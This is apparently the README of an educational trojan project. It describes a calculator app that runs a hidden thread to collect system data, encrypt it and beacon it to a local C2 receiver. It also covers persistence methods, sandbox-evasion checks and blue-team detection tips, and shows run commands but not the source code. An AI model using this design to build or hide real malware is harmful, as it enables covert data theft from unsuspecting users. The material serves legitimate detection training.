# Trojan Application Builder

Security defenders can't detect what they don't understand.  This project builds
a complete educational trojan from scratch: a legitimate calculator GUI runs in
the foreground while a background thread collects system information, encrypts it
with Fernet, and beacons it to a local receiver.  Cross-platform persistence
configuration, anti-analysis heuristics, and a matching local C2 receiver are all
included.  Everything communicates on localhost only — this tool never touches an
external network.

> **Language:** Python 3.10+ &nbsp;|&nbsp; **Dependencies:** `cryptography` &nbsp;|&nbsp; **Run ONLY in an isolated VM**

---

## Who This Is For

| Audience | Use case |
|----------|----------|
| **Security students** | Understand exactly how trojans operate at the code level |
| **Blue teamers** | Build YARA rules and detection signatures against a known sample |
| **Malware analysts** | Practice static + dynamic analysis on code you can read |
| **SOC trainees** | Learn what to look for when a "calculator" is phoning home |

---

## Project Structure

```
20-trojan-app-builder/
├── LICENSE
├── README.md
├── .gitignore
├── requirements.txt
├── src/
│   ├── trojan/
│   │   ├── calculator.py    ← Legitimate tkinter GUI + payload launcher
│   │   ├── payload.py       ← Background daemon thread orchestrator
│   │   ├── collector.py     ← System info + file collection
│   │   ├── persistence.py   ← Cross-platform persistence config
│   │   ├── crypto.py        ← Fernet encrypt/decrypt
│   │   ├── antianalysis.py  ← Sandbox detection heuristics
│   │   └── beacon.py        ← Encrypted HTTP beacon to receiver
│   └── server/
│       └── receiver.py      ← Local C2 receiver (decrypts beacons)
├── tests/
│   └── test_modules.py      ← 30 unit tests (no GUI, no network, no system writes)
└── docs/
    └── NOTES.md
```

---

## Setup

```bash
# In an isolated VM only
git clone https://github.com/NullAILab/nullai-trojan-demo.git
cd nullai-trojan-demo
pip install -r requirements.txt
```

---

## Usage

### 1. Start the local receiver first

```bash
# Run the receiver — it will print when beacons arrive
python src/server/receiver.py --key <FERNET_KEY> --port 4444
```

### 2. Run the trojan (in the same isolated VM)

```bash
python src/trojan/calculator.py --host 127.0.0.1 --port 4444 --interval 10
# → Calculator GUI opens
# → Key printed to terminal — paste it into the receiver command above
# → Beacons arrive at receiver every 10 seconds
```

### 3. Run with GUI only (no payload — for development)

```bash
python src/trojan/calculator.py --no-payload
```

---

## How It Works

### Dual-thread architecture

```
Main thread:                Background thread (PayloadThread):
┌────────────────────┐      ┌──────────────────────────────────┐
│  Calculator GUI    │      │ 1. Check for sandbox indicators  │
│  (fully functional)│      │ 2. Collect system info           │
│                    │      │ 3. Encrypt payload (Fernet)      │
│  User sees only    │      │ 4. POST to localhost receiver    │
│  the calculator    │      │ 5. Sleep interval, repeat        │
└────────────────────┘      └──────────────────────────────────┘
      ↕ same process — user never sees the background thread
```

### Encryption flow

```
SystemInfo dict
    → JSON encode
    → Fernet encrypt (AES-128-CBC + HMAC-SHA256)
    → base64 encode
    → HTTP POST {"session": ..., "data": "<encrypted>"}
    → Receiver decrypts with same key
    → Prints plaintext beacon to terminal
```

### Persistence (config generated, not auto-applied)

| Platform | Method | Location |
|----------|--------|----------|
| Windows | Registry Run key | `HKCU\...\Run\AppUpdater` |
| Linux | systemd user service | `~/.config/systemd/user/` |
| macOS | LaunchAgent plist | `~/Library/LaunchAgents/` |
| Other | cron @reboot | per-user crontab |

---

## Detection Methods — Blue Team Focus

| Layer | What to detect |
|-------|---------------|
| **Process** | `python.exe` / `calculator` making outbound connections |
| **Network** | Periodic HTTP POST to localhost from a GUI app |
| **File system** | App writing to `~/.config/systemd/user/` or registry |
| **Memory** | Two threads with very different behaviour in one process |
| **YARA** | Strings: `Fernet`, `PayloadThread`, `beacon`, `encrypt_dict` |
| **Imports** | Network + crypto imports inside a calculator binary |

---

## Anti-Analysis Heuristics (Educational)

The payload thread checks these indicators before running:

| Check | Indicator |
|-------|-----------|
| CPU count < 2 | Sandbox VMs typically have 1–2 cores |
| Env vars (SANDBOX, CUCKOO) | Many sandboxes set these |
| VM product name in DMI | VMware / VirtualBox / QEMU |
| Username matches known sandbox names | "sandbox", "malware", "cuckoo" |
| Uptime < 5 minutes | Freshly booted sandbox |

---

## Running the Tests

```bash
python -m pytest tests/ -v
```

Expected: **30 tests passed**.  No GUI, no network, no filesystem writes.

---

## Learning Objectives

- [ ] Understand the dual-thread trojan architecture
- [ ] Understand how Fernet (AES + HMAC) protects exfiltrated data
- [ ] Understand cross-platform persistence mechanisms
- [ ] Understand anti-analysis heuristics and their limitations
- [ ] Write a YARA rule that detects this specific trojan
- [ ] Analyse the trojan with Wireshark, Process Monitor, or strings

---

## References

- [MITRE ATT&CK — Persistence](https://attack.mitre.org/tactics/TA0003/)
- [MITRE T1071.001 — Web Protocols](https://attack.mitre.org/techniques/T1071/001/)
- [cryptography.io — Fernet](https://cryptography.io/en/latest/fernet/)
- [Cuckoo Sandbox](https://cuckoosandbox.org/)

---

## License

MIT — see [LICENSE](LICENSE).  Read the Responsible Use Guidelines.

---

*NullAI Lab — Trojan Application Builder (Educational)*
